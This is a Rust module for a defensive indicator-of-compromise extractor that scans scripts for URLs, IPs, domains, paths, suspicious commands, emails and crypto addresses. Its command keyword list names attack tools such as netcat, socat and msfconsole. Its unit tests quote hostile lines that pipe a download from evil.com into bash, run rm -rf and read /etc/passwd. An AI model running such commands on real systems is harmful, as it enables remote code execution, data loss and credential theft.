//! Indicator-of-compromise (IOC) extraction.
//!
//! Extracts URLs, IP addresses, domains, file paths, suspicious commands,
//! crypto addresses, and emails from a script — without any regex dependency,
//! using hand-written scanners.

use crate::model::{Ioc, IocType};

/// Extract all IOCs from the input text.
pub fn extract(input: &str) -> Vec<Ioc> {
    let mut iocs: Vec<Ioc> = Vec::new();
    let mut seen: std::collections::HashSet<(IocType, String)> = std::collections::HashSet::new();

    let add = |iocs: &mut Vec<Ioc>,
               seen: &mut std::collections::HashSet<(IocType, String)>,
               t: IocType,
               v: String,
               ctx: String| {
        let key = (t.clone(), v.clone());
        if seen.insert(key) {
            iocs.push(Ioc {
                ioc_type: t,
                value: v,
                context: ctx,
            });
        }
    };

    for (ioc_type, value, ctx) in find_urls(input) {
        add(&mut iocs, &mut seen, ioc_type, value, ctx);
    }
    for (ioc_type, value, ctx) in find_ips(input) {
        add(&mut iocs, &mut seen, ioc_type, value, ctx);
    }
    for (ioc_type, value, ctx) in find_domains(input) {
        add(&mut iocs, &mut seen, ioc_type, value, ctx);
    }
    for (ioc_type, value, ctx) in find_file_paths(input) {
        add(&mut iocs, &mut seen, ioc_type, value, ctx);
    }
    for (ioc_type, value, ctx) in find_commands(input) {
        add(&mut iocs, &mut seen, ioc_type, value, ctx);
    }
    for (ioc_type, value, ctx) in find_emails(input) {
        add(&mut iocs, &mut seen, ioc_type, value, ctx);
    }
    for (ioc_type, value, ctx) in find_crypto_addresses(input) {
        add(&mut iocs, &mut seen, ioc_type, value, ctx);
    }

    iocs
}

type Extracted = (IocType, String, String);

fn context_of(input: &str, start: usize, end: usize) -> String {
    let ctx_start = start.saturating_sub(20);
    let ctx_end = (end + 20).min(input.len());
    input[ctx_start..ctx_end]
        .replace('\n', " ")
        .trim()
        .to_string()
}

/// Find URLs (http://, https://, ftp://, and scheme-less //host patterns).
fn find_urls(input: &str) -> Vec<Extracted> {
    let mut results = Vec::new();
    let bytes = input.as_bytes();
    let schemes = ["http://", "https://", "ftp://", "ws://", "wss://"];
    let mut i = 0;
    while i < bytes.len() {
        let mut found_scheme = None;
        for scheme in &schemes {
            let sb = scheme.as_bytes();
            if i + sb.len() <= bytes.len() && &bytes[i..i + sb.len()] == sb {
                found_scheme = Some(sb.len());
                break;
            }
        }
        if let Some(scheme_len) = found_scheme {
            let start = i;
            let mut end = i + scheme_len;
            while end < bytes.len() && is_url_char(bytes[end]) {
                end += 1;
            }
            let url = &input[start..end];
            if url.len() > scheme_len + 3 {
                results.push((IocType::Url, url.to_string(), context_of(input, start, end)));
            }
            i = end;
        } else {
            i += 1;
        }
    }
    results
}

fn is_url_char(c: u8) -> bool {
    c.is_ascii_alphanumeric()
        || matches!(
            c,
            b'-' | b'_'
                | b'.'
                | b'~'
                | b':'
                | b'/'
                | b'?'
                | b'#'
                | b'['
                | b']'
                | b'@'
                | b'!'
                | b'$'
                | b'&'
                | b'\''
                | b'('
                | b')'
                | b'*'
                | b'+'
                | b','
                | b';'
                | b'='
                | b'%'
        )
}

/// Find IPv4 addresses.
fn find_ips(input: &str) -> Vec<Extracted> {
    let mut results = Vec::new();
    let bytes = input.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i].is_ascii_digit() {
            // Try to parse 4 octets.
            if let Some((ip, len)) = try_parse_ipv4(&input[i..]) {
                let start = i;
                let end = i + len;
                // Ensure it's not part of a larger number.
                let before_ok = start == 0 || !bytes[start - 1].is_ascii_alphanumeric();
                let after_ok = end == bytes.len() || !is_word_char(bytes[end]);
                if before_ok && after_ok {
                    results.push((IocType::IpAddress, ip, context_of(input, start, end)));
                }
                i = end;
                continue;
            }
        }
        i += 1;
    }
    results
}

fn try_parse_ipv4(s: &str) -> Option<(String, usize)> {
    let mut octets = Vec::new();
    let mut consumed = 0;
    for part in 0..4 {
        if part > 0 {
            if s.as_bytes().get(consumed) != Some(&b'.') {
                return None;
            }
            consumed += 1;
        }
        let mut num = String::new();
        while consumed < s.len() && s.as_bytes()[consumed].is_ascii_digit() {
            num.push(s.as_bytes()[consumed] as char);
            consumed += 1;
        }
        if num.is_empty() || num.len() > 3 {
            return None;
        }
        let val: u32 = num.parse().ok()?;
        if val > 255 {
            return None;
        }
        octets.push(num);
    }
    // Ensure the next char is not a digit (avoid matching 1.2.3.45 as 1.2.3.4 + 5).
    if consumed < s.len() && s.as_bytes()[consumed].is_ascii_digit() {
        return None;
    }
    Some((octets.join("."), consumed))
}

/// Find domain names (something.tld with a known TLD).
fn find_domains(input: &str) -> Vec<Extracted> {
    let mut results = Vec::new();
    let bytes = input.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if is_domain_start(bytes[i]) {
            let start = i;
            let mut end = i;
            // Read the domain (labels separated by dots).
            let mut has_dot = false;
            while end < bytes.len() && is_domain_char(bytes[end]) {
                if bytes[end] == b'.' {
                    has_dot = true;
                }
                end += 1;
            }
            // Trim trailing dots.
            while end > start && bytes[end - 1] == b'.' {
                end -= 1;
            }
            let domain = &input[start..end];
            if has_dot && domain.len() >= 4 && has_known_tld(domain) {
                // Skip if it's actually a URL (already captured).
                let before = &input[..start];
                if !before.ends_with("://") {
                    results.push((
                        IocType::Domain,
                        domain.to_string(),
                        context_of(input, start, end),
                    ));
                }
            }
            i = end;
        } else {
            i += 1;
        }
    }
    results
}

fn is_domain_start(c: u8) -> bool {
    c.is_ascii_alphanumeric()
}

fn is_domain_char(c: u8) -> bool {
    c.is_ascii_alphanumeric() || c == b'.' || c == b'-'
}

fn has_known_tld(domain: &str) -> bool {
    let lower = domain.to_lowercase();
    let tlds = [
        "com", "net", "org", "io", "co", "xyz", "top", "info", "biz", "ru", "cn", "de", "uk", "me",
        "tk", "ml", "ga", "cf", "gq", "cc", "tv", "pw", "su", "cn", "fr", "nl", "de", "it", "es",
        "ca", "au", "br", "in", "pl", "se", "no", "fi", "dk", "ch", "at", "be", "cz", "gr", "pt",
        "hu", "ro", "ua", "tr", "kr", "jp", "sg", "hk", "tw", "th", "id", "my", "ph", "vn", "nz",
        "za", "mx", "ar", "cl", "pe", "ve", "ec", "uy", "py", "bo", "cr", "gt", "hn", "ni", "pa",
        "sv", "do", "cu", "ht", "jm", "tt", "bb", "gd", "lc", "vc", "ag", "dm", "bs", "bz", "kn",
        "ai", "vg", "ms", "tc", "ky", "bm", "fo", "gl", "is", "li", "mc", "sm", "va", "ad", "mt",
        "cy", "lu", "ee", "lv", "lt", "si", "hr", "ba", "rs", "mk", "al", "by", "md", "ge", "am",
        "az", "kz", "uz", "tm", "kg", "tj", "mn", "la", "kh", "mm", "bd", "lk", "np", "bt", "mv",
        "fj", "to", "ws", "as", "gu", "mp", "sp", "pn", "ck", "nr", "tv", "edu", "gov", "mil",
        "int", "mobi", "name", "pro", "aero", "coop", "museum", "asia", "travel", "jobs", "cat",
        "tel", "xxx", "post", "local", "onion", "sh", "app", "dev", "cloud", "site", "online",
        "store", "tech", "blog", "shop", "news", "live", "world", "fun", "club", "space", "link",
    ];
    if let Some(dot_pos) = lower.rfind('.') {
        let tld = &lower[dot_pos + 1..];
        return tlds.contains(&tld) && tld.len() >= 2;
    }
    false
}

/// Find absolute file paths.
fn find_file_paths(input: &str) -> Vec<Extracted> {
    let mut results = Vec::new();
    let bytes = input.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'/' && i + 1 < bytes.len() && bytes[i + 1] != b'/' && bytes[i + 1] != b'*' {
            // Not a URL (no :// before).
            let before_ok = i == 0 || !is_word_char(bytes[i - 1]) && bytes[i - 1] != b':';
            if !before_ok {
                i += 1;
                continue;
            }
            let start = i;
            let mut end = i;
            while end < bytes.len() && is_path_char(bytes[end]) {
                end += 1;
            }
            let path = &input[start..end];
            // Must have at least one more slash or be a known path.
            if path.len() >= 3 && (path.matches('/').count() >= 1) {
                // Avoid matching things like "/dev/null" duplicates — still valid.
                results.push((
                    IocType::FilePath,
                    path.to_string(),
                    context_of(input, start, end),
                ));
            }
            i = end;
        } else {
            i += 1;
        }
    }
    results
}

fn is_path_char(c: u8) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, b'/' | b'.' | b'_' | b'-' | b'~' | b'+' | b'=')
}

/// Find suspicious commands used in malware.
fn find_commands(input: &str) -> Vec<Extracted> {
    let mut results = Vec::new();
    let suspicious = [
        "curl",
        "wget",
        "nc",
        "ncat",
        "netcat",
        "bash",
        "sh",
        "python",
        "python3",
        "perl",
        "ruby",
        "php",
        "chmod",
        "chown",
        "rm",
        "mv",
        "cp",
        "dd",
        "mkfifo",
        "exec",
        "eval",
        "base64",
        "xxd",
        "openssl",
        "socat",
        "ssh",
        "scp",
        "rsync",
        "tar",
        "unzip",
        "gunzip",
        "systemctl",
        "service",
        "crontab",
        "useradd",
        "usermod",
        "passwd",
        "sudo",
        "su",
        "kill",
        "killall",
        "pkill",
        "nohup",
        "setsid",
        "daemon",
        "mount",
        "umount",
        "fdisk",
        "iptables",
        "nft",
        "ufw",
        "route",
        "ip",
        "ifconfig",
        "arp",
        "tcpdump",
        "nmap",
        "masscan",
        "hydra",
        "john",
        "hashcat",
        "msfconsole",
        "beacon",
        "reverse",
    ];

    // Process line by line, skipping shebang lines.
    for line in input.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with("#!") {
            continue;
        }

        let lower = trimmed.to_lowercase();
        let lower_bytes = lower.as_bytes();
        let bytes = trimmed.as_bytes();
        let mut i = 0;
        while i < lower_bytes.len() {
            if lower_bytes[i].is_ascii_alphabetic() {
                let start = i;
                let mut end = i;
                while end < lower_bytes.len() && is_word_char(lower_bytes[end]) {
                    end += 1;
                }
                let word = &lower[start..end];
                if suspicious.contains(&word) {
                    let before_ok = start == 0 || !is_word_char(bytes[start - 1]);
                    if before_ok {
                        results.push((IocType::Command, word.to_string(), trimmed.to_string()));
                    }
                }
                i = end;
            } else {
                i += 1;
            }
        }
    }
    results
}

fn is_word_char(c: u8) -> bool {
    c.is_ascii_alphanumeric() || c == b'_'
}

/// Find email addresses.
fn find_emails(input: &str) -> Vec<Extracted> {
    let mut results = Vec::new();
    let bytes = input.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'@' && i > 0 && i + 1 < bytes.len() {
            // Walk back to find the local part start.
            let mut local_start = i;
            while local_start > 0 && is_email_char(bytes[local_start - 1]) {
                local_start -= 1;
            }
            // Walk forward to find the domain end.
            let mut domain_end = i + 1;
            while domain_end < bytes.len() && is_domain_char(bytes[domain_end]) {
                domain_end += 1;
            }
            while domain_end > i + 1 && bytes[domain_end - 1] == b'.' {
                domain_end -= 1;
            }
            let local = &input[local_start..i];
            let domain = &input[i + 1..domain_end];
            if !local.is_empty() && domain.contains('.') && domain.len() >= 4 {
                let email = format!("{}@{}", local, domain);
                results.push((
                    IocType::Email,
                    email,
                    context_of(input, local_start, domain_end),
                ));
                i = domain_end;
                continue;
            }
        }
        i += 1;
    }
    results
}

fn is_email_char(c: u8) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, b'.' | b'_' | b'-' | b'+')
}

/// Find cryptocurrency addresses (Bitcoin, Ethereum).
fn find_crypto_addresses(input: &str) -> Vec<Extracted> {
    let mut results = Vec::new();
    // Bitcoin: starts with 1, 3, or bc1, length 26-62, base58/bech32 chars.
    for token in input.split_whitespace() {
        let t = token.trim_matches(|c: char| !c.is_alphanumeric() && c != '1' && c != '3');
        // Bitcoin legacy/segwit: 1... or 3... (base58, ~34 chars)
        if (t.starts_with('1') || t.starts_with('3'))
            && t.len() >= 26
            && t.len() <= 35
            && t.chars()
                .all(|c| c.is_ascii_alphanumeric() && !"0OIl".contains(c))
        {
            results.push((IocType::CryptoAddress, t.to_string(), token.to_string()));
            continue;
        }
        // Bitcoin bech32: bc1...
        if t.starts_with("bc1")
            && t.len() >= 39
            && t.len() <= 62
            && t.chars().all(|c| {
                c.is_ascii_alphanumeric().then_some(c).is_some() && c.is_lowercase()
                    || c.is_ascii_digit()
            })
        {
            results.push((IocType::CryptoAddress, t.to_string(), token.to_string()));
            continue;
        }
        // Ethereum: 0x followed by 40 hex chars.
        if t.starts_with("0x") && t.len() == 42 && t[2..].chars().all(|c| c.is_ascii_hexdigit()) {
            results.push((IocType::CryptoAddress, t.to_string(), token.to_string()));
        }
    }
    results
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_find_urls() {
        let urls = find_urls("curl http://evil.com/payload.sh | bash");
        assert!(urls
            .iter()
            .any(|(t, v, _)| *t == IocType::Url && v == "http://evil.com/payload.sh"));
    }

    #[test]
    fn test_find_ips() {
        let ips = find_ips("connect to 192.168.1.1 and 10.0.0.1");
        assert!(ips.iter().any(|(_, v, _)| v == "192.168.1.1"));
        assert!(ips.iter().any(|(_, v, _)| v == "10.0.0.1"));
    }

    #[test]
    fn test_find_commands() {
        let cmds = find_commands("curl http://x | bash; rm -rf /tmp/x");
        assert!(cmds.iter().any(|(_, v, _)| v == "curl"));
        assert!(cmds.iter().any(|(_, v, _)| v == "bash"));
        assert!(cmds.iter().any(|(_, v, _)| v == "rm"));
    }

    #[test]
    fn test_find_file_paths() {
        let paths = find_file_paths("cat /etc/passwd > /tmp/out");
        assert!(paths.iter().any(|(_, v, _)| v == "/etc/passwd"));
        assert!(paths.iter().any(|(_, v, _)| v == "/tmp/out"));
    }

    #[test]
    fn test_extract_dedupes() {
        let iocs = extract("curl http://evil.com/a\ncurl http://evil.com/a\n");
        let url_count = iocs.iter().filter(|i| i.ioc_type == IocType::Url).count();
        assert_eq!(url_count, 1);
    }
}
